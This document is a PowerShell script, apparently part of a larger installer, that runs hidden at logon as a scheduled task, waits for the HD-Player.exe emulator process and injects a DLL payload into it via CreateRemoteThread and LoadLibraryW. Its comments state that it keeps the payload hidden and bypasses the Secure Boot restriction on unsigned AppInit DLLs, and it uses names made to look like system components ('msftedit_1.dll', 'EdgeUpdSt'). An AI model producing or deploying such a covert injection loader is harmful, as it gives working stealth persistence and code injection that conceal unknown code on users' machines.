# watchdog.ps1 - hidden fallback loader for PCs where AppInit is refused.
#
# Secure Boot makes Windows load ONLY signed AppInit DLLs, so an unsigned
# payload can never arrive that way. This script is the alternative that keeps
# the payload hidden: it runs at logon (scheduled task, hidden), waits for
# HD-Player.exe, and injects the payload into it once per emulator start.
#
# It is started by install.ps1 with the payload path next to it
# (msftedit_1.dll in the same folder) and stopped by -Uninstall.
$ErrorActionPreference = 'SilentlyContinue'

$dll = Join-Path $PSScriptRoot 'msftedit_1.dll'
if (-not (Test-Path -LiteralPath $dll)) { return }

Add-Type @'
using System;
using System.Runtime.InteropServices;
public static class Inj
{
    [DllImport("kernel32.dll", SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool i, int pid);
    [DllImport("kernel32.dll", SetLastError=true)] public static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr a, UIntPtr s, uint t, uint p);
    [DllImport("kernel32.dll", SetLastError=true)] public static extern bool WriteProcessMemory(IntPtr h, IntPtr a, byte[] b, UIntPtr s, out UIntPtr w);
    [DllImport("kernel32.dll", SetLastError=true)] public static extern IntPtr GetProcAddress(IntPtr m, string n);
    [DllImport("kernel32.dll", SetLastError=true)] public static extern IntPtr GetModuleHandle(string n);
    [DllImport("kernel32.dll", SetLastError=true)] public static extern IntPtr CreateRemoteThread(IntPtr h, IntPtr a, UIntPtr s, IntPtr start, IntPtr p, uint f, IntPtr tid);
    [DllImport("kernel32.dll")] public static extern uint WaitForSingleObject(IntPtr h, uint ms);
    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
    [DllImport("kernel32.dll")] public static extern bool VirtualFreeEx(IntPtr h, IntPtr a, UIntPtr s, uint t);
    [DllImport("kernel32.dll", SetLastError=true, CharSet=CharSet.Unicode)] public static extern IntPtr OpenFileMapping(uint a, bool i, string n);

    public static bool IsUp()
    {
        IntPtr h = OpenFileMapping(0x0004, false, "Local\\EdgeUpdSt");
        if (h == IntPtr.Zero) return false;
        CloseHandle(h);
        return true;
    }

    public static bool Inject(int pid, string path)
    {
        IntPtr h = OpenProcess(0x1F0FFF, false, pid);
        if (h == IntPtr.Zero) return false;
        byte[] b = System.Text.Encoding.Unicode.GetBytes(path + "\0");
        IntPtr r = VirtualAllocEx(h, IntPtr.Zero, (UIntPtr)b.Length, 0x3000, 0x04);
        if (r == IntPtr.Zero) { CloseHandle(h); return false; }
        UIntPtr w;
        if (!WriteProcessMemory(h, r, b, (UIntPtr)b.Length, out w)) { CloseHandle(h); return false; }
        IntPtr ll = GetProcAddress(GetModuleHandle("kernel32.dll"), "LoadLibraryW");
        IntPtr t = CreateRemoteThread(h, IntPtr.Zero, UIntPtr.Zero, ll, r, 0, IntPtr.Zero);
        if (t == IntPtr.Zero) { CloseHandle(h); return false; }
        WaitForSingleObject(t, 10000);
        CloseHandle(t);
        VirtualFreeEx(h, r, UIntPtr.Zero, 0x8000);
        CloseHandle(h);
        return true;
    }
}
'@

while ($true) {
    $p = Get-Process HD-Player -ErrorAction SilentlyContinue | Select-Object -First 1
    if ($p -and -not [Inj]::IsUp()) {
        $ok = [Inj]::Inject($p.Id, $dll)
        if (-not $ok) {
            # One line per failure, in our own hidden folder: "it did nothing"
            # has to be diagnosable from the outside.
            try {
                $err = [Runtime.InteropServices.Marshal]::GetLastWin32Error()
                Add-Content -LiteralPath (Join-Path $PSScriptRoot 'watch.log') -Value ("{0} inject pid={1} failed err={2}" -f (Get-Date -Format HH:mm:ss), $p.Id, $err)
            } catch { }
        }
    }
    Start-Sleep -Seconds 4
}
